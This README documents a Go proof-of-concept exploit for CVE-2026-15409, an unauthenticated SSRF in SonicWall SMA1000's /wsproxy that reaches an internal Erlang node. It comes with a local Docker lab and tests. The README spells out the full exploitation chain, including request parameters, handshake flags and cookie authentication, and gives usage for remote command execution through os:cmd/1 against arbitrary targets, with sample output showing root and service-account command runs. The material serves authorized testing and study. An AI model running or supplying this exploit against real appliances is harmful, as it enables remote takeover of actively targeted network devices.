# CVE-2026-15409 - sma15409

> ## Disclaimer
>
> **FOR AUTHORIZED TESTING ONLY!**
>
> **For educational purposes and authorized security testing only.** Use these
> materials only against systems you own or have explicit written permission to
> test. Unauthorized access, disruption, and any unlawful use are prohibited; the
> author does not endorse such actions and accepts no liability for damage
> resulting from use of these materials. Everything is provided "as is", without
> warranties. By using this repository you accept full responsibility for your
> actions and compliance with applicable law.
>
> The lab runs locally only and binds to `127.0.0.1`; do not expose it to
> untrusted networks.

Single-file Go proof-of-concept for CVE-2026-15409, the SonicWall SMA1000
WorkPlace `/wsproxy` SSRF that reaches the internal Erlang distribution node.
It works on one target per invocation and uses only the standard library.

- **check** (default) - performs the unauthenticated `/wsproxy` upgrade and
  the first step of the Erlang distribution handshake (`send_name` → `ok`),
  without a cookie or RPC.
- **exploit** - completes the Erlang distribution authentication and confirms
  `erlang:node/0` through `rex`.
- **exploit -cmd** - confirms the node and runs one command through
  `os:cmd/1` (as the `couchdb` service account on a real SMA1000).

This repository contains the PoC, a Docker Compose lab with both the
vulnerable and patched behaviour, and end-to-end tests proving the exploit
works on the vulnerable lab and fails on the patched one.

## Requirements

- Docker with Docker Compose
- Go 1.22+ (standard library only, no third-party modules)
- Python 3.8+ for the test suite (standard library only)
- Internet access on first run to pull the `golang:1.27-alpine`,
  `erlang:25.3-slim` and `alpine:3.20` base images

## Quick start

```bash
docker compose up -d --build
go build -o sma15409 .
./sma15409 check   -t 127.0.0.1:18080 -s http -no-alt-ports
./sma15409 exploit -t 127.0.0.1:18080 -s http -no-alt-ports
./sma15409 exploit -t 127.0.0.1:18080 -s http -no-alt-ports -cmd "id; hostname"
```

On Windows use `sma15409.exe` and PowerShell; the arguments are identical.
`-s http` is required because the lab speaks plain HTTP on port `18080`
(default scheme is `https`), and `-no-alt-ports` keeps the probe to the lab
port (the default run also tries port `443`).

### Running services

| Service | Build | Local URL | Role |
|---|---|---|---|
| `vuln` | `./lab` | `http://127.0.0.1:18080` | Mock `/wsproxy` tunnel (SSRF to any host:port) + real Erlang/OTP 25 node on `127.0.0.1:1050` |
| `patched` | `./lab` | `http://127.0.0.1:18081` | Fixed `/wsproxy`: only the local management listener (`127.0.0.1:22`) is reachable, anything else is HTTP 403 |

How the lab is built:

- `lab/mockws.go` emulates the SMA1000 WorkPlace `/wsproxy` WebSocket
  tunnel: it upgrades the request, sends the 5-byte SMA ready frame, and then
  relays tunnel bytes. Requests are framed as masked base64 text messages
  from the client and base64 text frames back, matching the SMA Connect Agent
  protocol the PoC implements. In `vuln` mode it dials the `host`/`port`
  query parameters unchecked - that is the SSRF.
- The same container runs a real `erl` distribution node
  (`-name lab@127.0.0.1`, port `1050`) with the synthetic cookie
  `sma_lab_cookie_9f3c7a1e5b2d4c60`. The PoC's default `-cookie` is that
  same lab value so the lab works out of the box. On a real target pass the
  node's cookie explicitly with `-cookie`.
- OTP 25 is used deliberately: the PoC sends the legacy `dist_flags`
  `0x01070F94`, which OTP 25 accepts and OTP 26+ rejects as missing
  mandatory `V4_NC` / `UNLINK_ID`.

### Vulnerable lab (`:18080`)

```text
[*] check mode  target=127.0.0.1:18080  timeout=15s  retries=2
[+] 127.0.0.1:18080          VULNERABLE surface=/wsproxy@18080 node=lab@127.0.0.1
      erlang lab@127.0.0.1 flags=0xd07df7fbd creation=1700000000

[*] exploit mode  target=127.0.0.1:18080  timeout=15s  retries=2
[+] 127.0.0.1:18080          EXPLOITED surface=/wsproxy@18080 node=lab@127.0.0.1 flags=0xd07df7fbd
      erlang lab@127.0.0.1 flags=0xd07df7fbd creation=1700000000
      cmd id; hostname
      uid=0(root) gid=0(root) groups=0(root)
      lab-erlang-node
```

### Patched lab (`:18081`)

Same commands with port `18081`:

```bash
./sma15409 check   -t 127.0.0.1:18081 -s http -no-alt-ports
./sma15409 exploit -t 127.0.0.1:18081 -s http -no-alt-ports -cmd "id"
```

Expected output:

```text
[-] 127.0.0.1:18081          NOT_VULNERABLE detail=wsproxy HTTP 403
```

## Tests on both labs

`tests/test_versions.py` starts the compose lab, waits for both containers,
builds the PoC, and checks:

| Test | Expected |
|---|---|
| `check` on `:18080` | `VULNERABLE`, surface `/wsproxy...`, node `lab@127.0.0.1` |
| `exploit` on `:18080` | `EXPLOITED`, node `lab@127.0.0.1` |
| `exploit -cmd "id; hostname"` on `:18080` | `EXPLOITED`, output contains `uid=0(root)` |
| `check` on `:18081` | `NOT_VULNERABLE` |
| `exploit -cmd "id"` on `:18081` | `NOT_VULNERABLE` |

```powershell
python -m unittest tests.test_versions -v
```

```bash
python3 -m unittest tests.test_versions -v
```

The suite leaves the containers running for manual inspection.

## Usage

```text
sma15409 check   [options] -t TARGET
sma15409 exploit [options] -t TARGET [-cmd CMD]
sma15409 [options] -t TARGET
```

`-t` / `-target` accepts one target per invocation:

```text
192.0.2.10:443
192.0.2.10
sma.example.com
sma.example.com:443
https://sma.example.com
[2001:db8::1]:443
```

URL targets accept `http`, `https`, `ws` (treated as `http`) and `wss`
(treated as `https`); `-s` / `-scheme` overrides the URL scheme.

Defaults:

- Port `443`.
- Scheme `https` for all ports except `80` (`http`).

## Options

| Option | Default | Description |
|---|---|---|
| `-t`, `-target` | - | Single target: IP, IP:PORT, host:port, URL or [IPv6]:port |
| `-p`, `-port` | `443` | Default port when omitted |
| `-s`, `-scheme` | `auto` | `auto`, `http`, `https`; overrides the scheme of URL targets |
| `-timeout` | `15` | Per-connection/request timeout, seconds |
| `-retries` | `2` | Attempts per surface on transport errors, `1..10` |
| `-no-color` | off | Disable ANSI colors (also honors `NO_COLOR`) |
| `-no-alt-ports` | off | Do not add the extra port-443 surface when the target port is not 443 |
| `-o`, `-output` | - | Write the result to a readable text file |
| `-ws-path` | `/wsproxy` | WorkPlace wsproxy path |
| `-inner-host` | `0.0.0.0` | Internal host supplied to wsproxy |
| `-inner-port` | `1050` | Internal Erlang distribution port |
| `-service-type` | `SSH` | wsproxy `serviceType` parameter |
| `-bm-id` | `-3389<random>` | `bmID` value; the `-3389` prefix is added when missing |
| `-cookie` | `sma_lab_cookie_9f3c7a1e5b2d4c60` | Erlang distribution cookie (lab value; set the target's cookie) |
| `-node-name` | `go_<pid>@127.0.0.1` | Client Erlang node name |
| `-user-agent` | `SMA Connect Agent` | WebSocket upgrade `User-Agent` |
| `-origin` | auto | Override the WebSocket `Origin` header; default `scheme://host[:port]` |
| `-cmd` | - | Run one command via `os:cmd/1` after the node is confirmed |

## Check mode

Detection requests a WebSocket upgrade on the wsproxy endpoint and reads the
Erlang distribution status packet. No cookie, authentication or RPC is used.

Probed surfaces:

- The configured wsproxy path (default `/wsproxy`) on the target port.
- Alternate paths `/wsproxy` and `/workplace/wsproxy`.
- Port `443` when the target port is not `443` (unless `-no-alt-ports`).

The WebSocket upgrade request uses:

- `User-Agent: SMA Connect Agent`.
- Query parameters `bmID=-3389<suffix>`, `serviceType=SSH`, `host=0.0.0.0`,
  `port=1050`.
- `Sec-WebSocket-Protocol: binary`.

After `101 Switching Protocols`, the SMA ready frame (`0b 00 00 00 00`) is
consumed, then the Erlang `send_name` packet (`flags=0x01070F94`,
`creation=0`) is sent in a base64 text frame. A status packet `s` + `ok` /
`ok_simultaneous` confirms the vulnerability. The challenge packet is then
parsed for the peer node name, flags and creation value.

| Status | Meaning |
|---|---|
| `VULNERABLE` | wsproxy upgraded and the internal Erlang node answered `ok` |
| `NOT_VULNERABLE` | Target is reachable; wsproxy or Erlang handshake not confirmed |
| `ERROR` | Target is unreachable; TLS, network or timeout error |

## Exploit mode

Exploitation chain:

1. Request a WebSocket upgrade on the wsproxy endpoint and consume the SMA
   ready frame.
2. Complete the Erlang distribution handshake: `send_name` → status →
   challenge → `challenge_reply` (MD5 of cookie + decimal challenge) → verify
   `challenge_ack`.
3. Call `erlang:node/0` through the `rex` module to confirm code execution
   context.

With `-cmd`, the command is executed with the Erlang RPC `os:cmd/1` via `rex`
in the context of the `couchdb` service account, and the output is returned as
a binary term. The call blocks until the command completes; raise `-timeout`
for long-running commands.

| Status | Meaning |
|---|---|
| `EXPLOITED` | Erlang authentication and `erlang:node/0` RPC succeeded; the command (if any) returned output |
| `PARTIAL` | wsproxy reached an Erlang node, but the cookie was rejected, RPC failed, or the command failed |
| `NOT_VULNERABLE` | wsproxy or Erlang distribution not confirmed |
| `ERROR` | Network error or no response |

The default cookie `sma_lab_cookie_9f3c7a1e5b2d4c60` is the synthetic value
the bundled lab runs with. It is not a vendor default - on physical or virtual
SMA1000 appliances the Erlang cookie is per-install and must be supplied with
`-cookie`.

## Output

Console output has one result line, the Erlang node details, the command output
in exploit mode, and a summary. `-o FILE` writes the same result as readable
text:

```text
target:         192.0.2.10:443
status:         EXPLOITED
surface:        /wsproxy@443
node:           couchdb@127.0.0.1
peer_flags:     0xd07df7fbd
peer_creation:  1700000000
command:        id
command_output:
  uid=1010(couchdb) gid=1010(couchdb) groups=1010(couchdb)
elapsed_ms:     412
```

Exit codes: `0` - run completed or help printed; `2` - invalid arguments,
bad target, or output file error.

## Notes and limitations

- One target per invocation.
- TLS certificate verification is disabled; TLS 1.0+ and legacy cipher suites
  are supported.
- The WebSocket client is implemented without external dependencies: masked
  text frames carry base64-encoded tunnel data, server binary frames are read
  as raw bytes.
- The cookie required on a real target is per-install; override it with
  `-cookie` (the default is the lab value).
- The lab's Erlang node is OTP 25; the PoC sends legacy distribution flags
  that OTP 26+ rejects. A real SMA1000 runs an OTP version that accepts them.
- `os:cmd/1` blocks the Erlang process for the duration of the command;
  commands longer than `-timeout` may fail with a read timeout.
- `-cmd` runs one command per invocation; no files are written and no
  persistence is installed.
- `-retries` retries transport failures per surface; HTTP error responses
  from wsproxy are not retried.
- Only IPv4/URL/IPv6 single targets are accepted.

## Cleanup

```bash
docker compose down -v --remove-orphans
```

Removes both containers and the compose network. Images stay cached until
removed manually:

```bash
docker image rm sma-15409-vuln sma-15409-patched
```

## Files

```text
SMA-15409/
  README.md
  LICENSE                   # MIT
  go.mod
  main.go                   # PoC: check / exploit / -cmd
  docker-compose.yml        # vuln (:18080) + patched (:18081)
  lab/
    Dockerfile              # Go mock proxy + Erlang/OTP 25 node
    entrypoint.sh           # starts erl on 127.0.0.1:1050 and /mockws
    mockws.go               # /wsproxy websocket tunnel emulation
  tests/
    test_versions.py        # vulnerable vs patched end-to-end tests
```

## License

MIT - see [LICENSE](LICENSE).

## References and credits

- CVE: https://nvd.nist.gov/vuln/detail/CVE-2026-15409
- SonicWall PSIRT advisory: https://psirt.global.sonicwall.com/
- The `/wsproxy` SSRF chain to the internal Erlang node (and its use of
  `localhost:1050` / `os:cmd/1` as the `couchdb` account) was first documented
  by [Rapid7's MDR team](https://www.rapid7.com/blog/post/etr-rapid7-mdr-team-discovers-new-sonicwall-sma1000-zero-days-being-actively-exploited-cve-2026-15409-cve-2026-15410),
  whose write-up and [proof-of-concept](https://github.com/remmons-r7/rapid7-CVE-2026-15409)
  this tool's `check` and `exploit` modes are built on.
